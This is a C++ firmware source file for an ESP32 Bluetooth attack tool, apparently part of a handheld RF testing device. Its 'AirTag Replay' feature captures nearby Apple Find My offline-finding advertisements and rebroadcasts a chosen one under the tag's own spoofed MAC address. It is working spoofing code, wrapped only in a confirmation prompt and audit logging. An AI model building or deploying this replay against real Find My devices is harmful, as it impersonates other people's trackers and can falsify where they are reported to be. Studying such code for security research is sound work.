// AWOKxDAG — AirTag Replay (compiled as part of the sketch; see awok_common.h)
//
// Hybrid port of HaleHound-CYD v3.5.5 `bluetooth_attacks.cpp` AirTagReplay
// namespace (MIT, Jesse C. Hale) reimplemented on NimBLE for the Dual C5.
// Phase 1: passive scan captures Apple Find My Offline Finding advertisements
//          (company 0x004C, type 0x12, length 0x19) with MAC + full payload.
// Phase 2: replay a selected capture with its exact MAC and 31-byte payload.
//
// Active RF testing only; requires NimBLE Broadcaster with legacy advertising
// (and Observer for the capture scan), so unavailable on the headless bridge.

#if (CONFIG_BT_NIMBLE_ROLE_BROADCASTER && !CONFIG_BT_NIMBLE_EXT_ADV && \
     !defined(AWOK_HEADLESS))
#define AWOK_AIRTAG_SUPPORTED 1
#else
#define AWOK_AIRTAG_SUPPORTED 0
#endif

constexpr int kAirTagMaxTags = 4;
constexpr int kAirTagQueueSlots = 16;
constexpr uint32_t kAirTagReplayIntervalMs = 2000;
constexpr uint32_t kAirTagRedrawMs = 400;

struct AirTagHit {
  uint8_t mac[6] = {0};
  uint8_t mfg[32] = {0};
  uint8_t mfgLen = 0;
  int8_t rssi = -127;
};

struct AirTagCaptured {
  uint8_t mac[6] = {0};
  char macStr[18] = {0};
  uint8_t payload[31] = {0};
  uint8_t payloadLen = 31;
  uint8_t battery = 0;
  int8_t rssi = -127;
};

ToolQueue<AirTagHit, kAirTagQueueSlots> airTagHitQueue;
AirTagCaptured airTagTags[kAirTagMaxTags];
int airTagCount = 0;
int airTagSelected = -1;
bool airTagReplaying = false;
bool airTagScanning = false;
uint32_t airTagReplayCount = 0;
uint32_t airTagLastTxMs = 0;
uint32_t airTagLastDrawMs = 0;

#if AWOK_AIRTAG_SUPPORTED

class AirTagScanCallbacks : public NimBLEScanCallbacks {
 public:
  void onResult(const NimBLEAdvertisedDevice* device) override {
    if (!device) return;
    const uint32_t generation = airTagHitQueue.generation();
    if (!generation) return;
    for (uint8_t i = 0; i < device->getManufacturerDataCount(); ++i) {
      const std::string mfg = device->getManufacturerData(i);
      if (mfg.length() < 5 || mfg.length() > 32) continue;
      if (static_cast<uint8_t>(mfg[0]) != 0x4C ||
          static_cast<uint8_t>(mfg[1]) != 0x00)
        continue;
      if (static_cast<uint8_t>(mfg[2]) != 0x12) continue;  // Find My OF
      AirTagHit hit;
      memcpy(hit.mac, device->getAddress().getVal(), 6);
      hit.mfgLen = static_cast<uint8_t>(min(static_cast<size_t>(mfg.length()),
                                            sizeof(hit.mfg)));
      memcpy(hit.mfg, mfg.data(), hit.mfgLen);
      hit.rssi = device->getRSSI();
      airTagHitQueue.push(hit, generation);
      break;
    }
  }
};
AirTagScanCallbacks airTagCallbacks;

static int airTagIndexOfMac(const uint8_t* mac) {
  for (int i = 0; i < airTagCount; ++i) {
    if (memcmp(airTagTags[i].mac, mac, 6) == 0) return i;
  }
  return -1;
}

static void airTagMergeHit(const uint8_t* mac, const uint8_t* mfg,
                           uint8_t mfgLen, int8_t rssi, const char* macStr) {
  int index = airTagIndexOfMac(mac);
  if (index < 0) {
    if (airTagCount >= kAirTagMaxTags) return;
    index = airTagCount++;
    airTagTags[index] = AirTagCaptured();
    memcpy(airTagTags[index].mac, mac, 6);
    strncpy(airTagTags[index].macStr, macStr,
            sizeof(airTagTags[index].macStr) - 1);
    // Reconstruct the raw advertisement: [AD len][type=0xFF][mfg bytes...]
    const int copyLen = min(static_cast<int>(mfgLen), 29);
    airTagTags[index].payload[0] = static_cast<uint8_t>(1 + copyLen);
    airTagTags[index].payload[1] = 0xFF;
    airTagTags[index].payloadLen = static_cast<uint8_t>(2 + copyLen);
    memcpy(&airTagTags[index].payload[2], mfg, copyLen);
  }
  AirTagCaptured& tag = airTagTags[index];
  tag.rssi = rssi;
  if (mfgLen > 4) tag.battery = static_cast<uint8_t>((mfg[4] >> 6) & 0x03);
  Serial.printf("$AIRTAG,TAG,%s,%d,%u\n", tag.macStr,
                static_cast<int>(tag.rssi), tag.battery);
}

static void airTagBeginScan() {
  NimBLEScan* scan = NimBLEDevice::getScan();
  configureBleScan(scan, &airTagCallbacks, false, 80, 80, 0);
  if (scan->start(0, false, true)) {
    airTagScanning = true;
    Serial.println("[airtag] capture scan started");
  } else {
    airTagScanning = false;
  }
}

static void airTagEndScan() {
  if (!airTagScanning) return;
  airTagScanning = false;
  NimBLEScan* scan = NimBLEDevice::getScan();
  if (scan) {
    scan->stop();
    scan->clearResults();
  }
}

static void airTagEmitReplay() {
  if (airTagSelected < 0 || airTagSelected >= airTagCount) return;
  const AirTagCaptured& tag = airTagTags[airTagSelected];
  NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
  if (!adv) return;
  if (adv->isAdvertising()) adv->stop();
  adv->clearData();
  NimBLEDevice::setOwnAddr(tag.mac);
  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
  adv->setConnectableMode(BLE_GAP_CONN_MODE_NON);
  adv->setDiscoverableMode(BLE_GAP_DISC_MODE_NON);
  adv->setMinInterval(0x20);
  adv->setMaxInterval(0x20);
  NimBLEAdvertisementData data;
  if (!data.addData(tag.payload, tag.payloadLen) ||
      !adv->setAdvertisementData(data))
    return;
  if (adv->start(0)) ++airTagReplayCount;
}

static void airTagStartReplay() {
  if (airTagCount == 0) return;
  if (airTagSelected < 0 || airTagSelected >= airTagCount) airTagSelected = 0;
  airTagEndScan();
  airTagReplaying = true;
  airTagReplayCount = 0;
  airTagLastTxMs = 0;
  Serial.printf("[airtag] replaying %s\n", airTagTags[airTagSelected].macStr);
  recordFirmwareAudit("active_test", "airtag_replay_start", "success",
                      "address=" + String(airTagTags[airTagSelected].macStr));
}

static void airTagStopReplay() {
  if (!airTagReplaying) return;
  airTagReplaying = false;
  if (NimBLEDevice::isInitialized()) {
    NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
    if (adv) {
      adv->stop();
      adv->clearData();
    }
  }
  Serial.printf("[airtag] replay stopped; %lu advert(s)\n",
                static_cast<unsigned long>(airTagReplayCount));
  recordFirmwareAudit(
      "active_test", "airtag_replay_stop", "success",
      "frames=" + String(airTagReplayCount) +
          (airTagSelected >= 0 && airTagSelected < airTagCount
               ? "; address=" + String(airTagTags[airTagSelected].macStr)
               : String("")));
}
#endif

static const char* airTagBatteryStr(uint8_t level) {
  switch (level & 0x03) {
    case 0: return "FULL";
    case 1: return "MED";
    case 2: return "LOW";
    default: return "CRIT";
  }
}

static const char* airTagProximityStr(int rssi) {
  if (rssi > -40) return "< 1m";
  if (rssi > -55) return "1-3m";
  if (rssi > -70) return "3-8m";
  if (rssi > -85) return "8-15m";
  return "> 15m";
}

void drawAirTagReplay() {
  currentView = View::kAirTagReplay;
  display.fillScreen(kBackground);
#if !AWOK_AIRTAG_SUPPORTED
  drawHeader("AIRTAG REPLAY", "not available on this build");
  display.setTextSize(1);
  display.setTextColor(kWarn, kBackground);
  display.setCursor(scaleX(8), scaleY(64));
  display.print("AirTag Replay needs BLE Broadcaster.");
  display.setTextColor(kMuted, kBackground);
  display.setCursor(scaleX(8), scaleY(84));
#ifdef AWOK_HEADLESS
  display.print("Bridge BLE hosts the phone link.");
  display.setCursor(scaleX(8), scaleY(98));
  display.print("Use the screen unit for BLE replay.");
#else
  display.print("NimBLE broadcaster role is off.");
  display.setCursor(scaleX(8), scaleY(98));
  display.print("Rebuild with broadcaster enabled.");
#endif
  drawConfirmBanner();
  drawFooter("Back", "Home");
  return;
#else
  const char* state = airTagReplaying
                          ? "replaying"
                          : (airTagScanning ? "scanning" : "paused");
  drawHeader("AIRTAG REPLAY", String(airTagCount) + " tag(s) | " + state);
  for (int i = 0; i < airTagCount && i < kAirTagMaxTags; ++i) {
    const AirTagCaptured& tag = airTagTags[i];
    char title[40];
    snprintf(title, sizeof(title), "...%02X:%02X:%02X  bat %s",
             tag.mac[5], tag.mac[4], tag.mac[3], airTagBatteryStr(tag.battery));
    char det[48];
    snprintf(det, sizeof(det), "%s  %d dBm  %s", tag.macStr,
             static_cast<int>(tag.rssi), airTagProximityStr(tag.rssi));
    const uint16_t outline = i == airTagSelected ? kGood : kBorder;
    drawMenuCard(kMenuFirstY + i * kMenuRowPitch, title, det, outline);
  }
  if (airTagCount == 0) {
    display.setTextColor(kMuted, kBackground);
    display.setCursor(scaleX(10), scaleY(74));
    display.print("Listening for Apple Find My (0x12)");
    display.setCursor(scaleX(10), scaleY(90));
    display.print("offline-finding advertisements...");
  }
  if (airTagReplaying) {
    display.setTextSize(1);
    display.setTextColor(kBad, kBackground);
    display.setCursor(scaleX(6), scaleY(262));
    display.printf("Replaying %lu advert(s)", static_cast<unsigned long>(airTagReplayCount));
  } else if (airTagCount > 0) {
    display.setTextSize(1);
    display.setTextColor(kMuted, kBackground);
    display.setCursor(scaleX(6), scaleY(262));
    display.print("Tap a tag to select it for replay.");
  }
  drawThreeButtonFooter("Back", airTagScanning ? "Pause" : "Scan",
                        airTagReplaying ? "Stop" : "Replay");
#endif
}

void startAirTagReplay() {
  if (!confirmActiveTest("AirTag Replay")) {
    airTagReplayActive = false;
    airTagScanning = false;
    airTagReplaying = false;
    drawAirTagReplay();
    return;
  }
#if !AWOK_AIRTAG_SUPPORTED
  airTagReplayActive = false;
  Serial.println("[airtag] unsupported on this build");
  drawAirTagReplay();
  return;
#else
  if (!stopActiveTools()) return;
  if (!ensureBleReady(false)) {
    airTagReplayActive = false;
    drawAirTagReplay();
    return;
  }
  if (!airTagHitQueue.begin()) {
    showToolMemoryError("AirTag Replay");
    return;
  }
  airTagCount = 0;
  airTagSelected = -1;
  airTagReplaying = false;
  airTagScanning = false;
  airTagReplayCount = 0;
  airTagLastTxMs = 0;
  airTagLastDrawMs = millis();
  signalMonitorActive = false;
  airTagReplayActive = true;
  recordFirmwareAudit("active_test", "airtag_scan_start", "success",
                      "Find My capture scan started");
  Serial.println("[airtag] started");
  airTagBeginScan();
  drawAirTagReplay();
#endif
}

void stopAirTagReplay() {
  if (!airTagReplayActive && !airTagReplaying && !airTagScanning) return;
#if AWOK_AIRTAG_SUPPORTED
  airTagEndScan();
  airTagStopReplay();
  airTagHitQueue.release();
  if (NimBLEDevice::isInitialized()) {
    NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
    if (adv) {
      adv->stop();
      adv->clearData();
    }
  }
  releaseBleMemory();
  recordFirmwareAudit("active_test", "airtag_stop", "stopped",
                      "tags=" + String(airTagCount) +
                          "; replays=" + String(airTagReplayCount));
#endif
  airTagReplayActive = false;
  airTagScanning = false;
  airTagReplaying = false;
  Serial.println("[airtag] stopped");
}

void updateAirTagReplay() {
  if (!airTagReplayActive || currentView != View::kAirTagReplay) return;
#if AWOK_AIRTAG_SUPPORTED
  const uint32_t now = millis();
  if (airTagScanning) {
    AirTagHit hit;
    while (airTagHitQueue.pop(hit)) {
      // Resolve the printable address from the captured wire bytes. The BLE
      // address bytes are stored LSB-first, so print MSB-first.
      char macStr[18];
      snprintf(macStr, sizeof(macStr), "%02X:%02X:%02X:%02X:%02X:%02X",
               hit.mac[5], hit.mac[4], hit.mac[3], hit.mac[2], hit.mac[1],
               hit.mac[0]);
      airTagMergeHit(hit.mac, hit.mfg, hit.mfgLen, hit.rssi, macStr);
    }
  }
  if (airTagReplaying) {
    if (now - airTagLastTxMs >= kAirTagReplayIntervalMs) {
      airTagLastTxMs = now;
      airTagEmitReplay();
    }
  }
  if (now - airTagLastDrawMs >= kAirTagRedrawMs) {
    airTagLastDrawMs = now;
    drawAirTagReplay();
  }
#endif
}

void handleAirTagReplayTouch(int x, int y) {
#if !AWOK_AIRTAG_SUPPORTED
  if (x < kDesignWidth / 2) drawAttacksMenu();
  else drawHome();
  return;
#else
  if (y >= kMenuFirstY && y < kFooterTopDesign) {
    const int row = (y - kMenuFirstY) / kMenuRowPitch;
    const int within = (y - kMenuFirstY) - row * kMenuRowPitch;
    if (row < kMenuPerPage && within < kMenuCardHeight && row < airTagCount) {
      airTagSelected = row;
      if (airTagReplaying) airTagStopReplay();
      drawAirTagReplay();
    }
    return;
  }
  if (y < kFooterTopDesign) return;
  if (x < 80) {
    stopAirTagReplay();
    drawAttacksMenu();
  } else if (x < 160) {
    if (airTagReplaying) airTagStopReplay();
    if (airTagScanning) {
      airTagEndScan();
    } else {
      airTagBeginScan();
    }
    drawAirTagReplay();
  } else {
    if (airTagReplaying) {
      airTagStopReplay();
      drawAirTagReplay();
    } else if (airTagCount > 0) {
      airTagStartReplay();
      drawAirTagReplay();
    }
  }
#endif
}
